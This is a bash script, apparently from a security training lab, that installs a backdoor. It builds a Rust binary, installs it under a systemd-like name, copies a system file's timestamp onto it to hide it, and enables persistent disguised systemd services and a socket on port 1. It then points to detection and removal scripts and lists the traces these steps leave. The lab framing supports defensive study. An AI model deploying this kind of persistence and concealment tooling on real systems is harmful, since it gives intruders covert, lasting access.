#!/usr/bin/env bash

set -u
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
NC='\033[0m'
ROOT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
FILES_DIR="$ROOT_DIR/files"
BUILD_DIR="$ROOT_DIR/systemd-user-tty-build"
RELEASE_BIN="$BUILD_DIR/target/release/systemd-user-tty-build"

log_info()
{
  printf "[${GREEN}INFO${NC}] %s\n" "$1"
}

log_warn()
{
  printf "[${YELLOW}WARN${NC}] %s\n" "$1"
}

log_fail()
{
  printf "[${RED}FAIL${NC}] %s\n" "$1" >&2
}

log_header()
{
  printf '\n%s\n' "$1"
  printf '%s\n' "$(printf '=%.0s' {1..50})"
}

check_prerequisites()
{
  log_header "Checking prerequisites"
  if [[ $EUID -ne 0 ]]; then
    log_fail "Please, run this with root privileges"
    exit 1
  fi
  if [[ ! -d "$BUILD_DIR" ]]; then
    log_fail "Missing build directory: $BUILD_DIR"
    exit 1
  fi
  if [[ ! -f "$BUILD_DIR/Cargo.toml" ]]; then
    log_fail "Missing Cargo.toml in: $BUILD_DIR"
    exit 1
  fi

  if ! command -v cargo >/dev/null 2>&1; then
    log_fail "cargo is not available. Install Cargo"
    exit 1
  fi

  if ! command -v systemctl >/dev/null 2>&1; then
    log_fail "systemctl is not available. We need that"
    exit 1
  fi

  log_info "All prerequisites met! Yay! Party"
}

build_binary()
{
  log_header "Step 1: Building the Rust binary"
  log_info "Building in release mode..."
  (
    cd "$BUILD_DIR" || exit 1
    cargo build --release
  )
  BUILD_STATUS=$?
  if [[ "$BUILD_STATUS" -ne 0 ]]; then
    log_fail "Rust build failed"
    exit "$BUILD_STATUS"
  fi
  if [[ ! -x "$RELEASE_BIN" ]]; then
    log_fail "Build done, but binary not found or not executable: $RELEASE_BIN"
    exit 1
  fi

  log_info "Binary ready: $RELEASE_BIN"
}

install_binary()
{
  log_header "Step 2: Installing the binary at /usr/bin/systemd-user-tty"
  if [[ ! -x "$RELEASE_BIN" ]]; then
    log_fail "Source binary not found or not executable: $RELEASE_BIN"
    exit 1
  fi
  install -m 0755 "$RELEASE_BIN" /usr/bin/systemd-user-tty
  if [[ $? -ne 0 ]]; then
    log_fail "Failed to install binary"
    exit 1
  fi
  log_info "Binary installed to /usr/bin/systemd-user-tty"
}

modify_binary_timestamp()
{
  log_header "Step 3: Modifying binary timestamp"
  touch -r /etc/passwd /usr/bin/systemd-user-tty
  if [[ $? -ne 0 ]]; then
    log_fail "Failed to modify binary timestamp"
    exit 1
  fi
  log_info "Binary timestamp set to match /etc/passwd"
  log_warn "Less suspicious timestamp ^^"
}

install_service()
{
  log_header "Step 4: Installing persistent systemd service"
  if [[ ! -f "$FILES_DIR/systemd-user-tty.service" ]]; then
    log_fail "Service file not found: $FILES_DIR/systemd-user-tty.service"
    exit 1
  fi
  install -m 0644 "$FILES_DIR/systemd-user-tty.service" /usr/lib/systemd/system/systemd-user-tty.service
  if [[ $? -ne 0 ]]; then
    log_fail "Failed to install service file"
    exit 1
  fi
  log_info "Service file installed"
  log_info "Reloading systemd daemon..."
  systemctl daemon-reload
  if [[ $? -ne 0 ]]; then
    log_fail "Failed to reload systemd daemon"
    exit 1
  fi
  log_info "Enabling and starting service..."
  systemctl enable --now systemd-user-tty.service
  if [[ $? -ne 0 ]]; then
    log_fail "Failed to enable/start service"
    exit 1
  fi
  log_info "Service enabled and started"
}

install_socket()
{
  log_header "Step 5: Installing socket and proxy service"
  if [[ ! -f "$FILES_DIR/systemd-init.socket" ]]; then
    log_fail "Socket file not found: $FILES_DIR/systemd-init.socket"
    exit 1
  fi
  if [[ ! -f "$FILES_DIR/systemd-init.service" ]]; then
    log_fail "Service file not found: $FILES_DIR/systemd-init.service"
    exit 1
  fi
  install -m 0644 "$FILES_DIR/systemd-init.socket" /usr/lib/systemd/system/systemd-init.socket
  if [[ $? -ne 0 ]]; then
    log_fail "Failed to install socket file"
    exit 1
  fi
  install -m 0644 "$FILES_DIR/systemd-init.service" /usr/lib/systemd/system/systemd-init.service
  if [[ $? -ne 0 ]]; then
    log_fail "Failed to install service file"
    exit 1
  fi
  log_info "Socket and proxy service files installed"
  log_info "Reloading systemd daemon..."
  systemctl daemon-reload
  if [[ $? -ne 0 ]]; then
    log_fail "Failed to reload systemd daemon"
    exit 1
  fi
  log_info "Enabling and starting socket..."
  systemctl enable --now systemd-init.socket
  if [[ $? -ne 0 ]]; then
    log_fail "Failed to enable/start socket"
    exit 1
  fi
  log_info "Socket enabled and started"
}

verify_installation()
{
  log_header "Step 6: Verifying installation"
  log_info "Service status:"
  systemctl status systemd-user-tty.service --no-pager
  echo ""
  log_info "Socket status:"
  systemctl status systemd-init.socket --no-pager
  echo ""
  log_info "Proxy service status:"
  systemctl status systemd-init.service --no-pager
  echo ""
  log_info "Process check:"
  ps -ef | grep -E 'systemd-user-tty|systemd-socket-proxyd' | grep -v grep
  echo ""
  log_info "Socket check:"
  ss -lxap | grep systemd-init.sock
  echo ""
  log_info "Service file locations:"
  systemctl cat systemd-user-tty.service
  echo ""
  systemctl cat systemd-init.socket
  echo ""
  systemctl cat systemd-init.service
  log_info "Target ip: $(hostname -I | awk '{print $1}')"
}

show_disclaimer()
{
  cat << 'EOF'
╔═══════════════════════════════════════════════════════════════════════════════╗
║                              DISCLAIMER                                       ║
╚═══════════════════════════════════════════════════════════════════════════════╝

This is for EDUCATIONAL PURPOSES ONLY. You are responsible for your actions.
The authors are not liable for any misuse of this material.

> This MUST run with EXPLICIT AUTHORIZATION
EOF
}

main()
{
  check_prerequisites
  build_binary
  install_binary
  modify_binary_timestamp
  install_service
  install_socket
  verify_installation
  log_header "Setup Complete"
  cat << 'EOF'

Backdoor is now installed and running. You can check with command: ss -tlnp

To go further:


1. DETECTION PHASE
   Run: ./scripts/detect_backdoor.sh

   You can check for:
   - Suspicious systemd units and their locations
   - Process and socket activity
   - Package ownership anomalies
   - Journal entries and logs
   - Misleading file and service names

2. CLEANUP PHASE
   Run: sudo ./scripts/remove_backdoor.sh

   You will:
   - Stop all active components
   - Disable systemd units
   - Delete installed files
   - Reload systemd
   - Verify complete removal

3. VERIFICATION
   After reboot, confirm that the backdoor is no longer present by running:
   ./scripts/detect_backdoor.sh
	 Check for open ports with:
	 ss -tlnp

Please, acknowledge the following:

> The binary names and service files imitate systemd conventions
> Timestamp modification is a basic concealment technique that leaves traces
> The Restart=always directive creates persistence
> The ListenStream=1 directive uses port 1
> Package integrity checks (dpkg/rpm) expose the fake files
> Journal logs record all starts, restarts, and connections
EOF

  log_info "For removal instructions, see: ./scripts/remove_backdoor.sh"
  log_info "For detection instructions, see: ./scripts/detect_backdoor.sh"
  log_info "You can check with command: ss -tlnp"
}

main "$@"